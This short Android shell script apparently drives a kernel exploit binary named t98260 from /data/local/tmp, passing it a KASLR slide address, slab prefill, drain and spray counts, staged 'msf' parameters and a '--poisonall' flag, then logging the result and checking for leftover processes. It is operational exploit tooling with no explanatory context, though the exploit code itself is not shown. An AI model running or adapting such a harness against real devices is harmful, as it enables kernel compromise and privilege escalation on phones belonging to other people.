#!/system/bin/sh
cd /data/local/tmp
ps -A -o PID,STAT,NAME 2>/dev/null | grep t98260
echo "--- run"
timeout 240 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 --drain 20000 \
    --pushers 90 --msf-pre 2000 --msf-slabs 100 --msf-stages 6 --msf-stage-ms 30 \
    --spray 2000 --poisonall --rounds 1 > /data/local/tmp/r.log 2>&1
echo "rc=$?"
tail -4 /data/local/tmp/r.log
echo "--- leftover"
ps -A -o PID,STAT,NAME 2>/dev/null | grep t98260
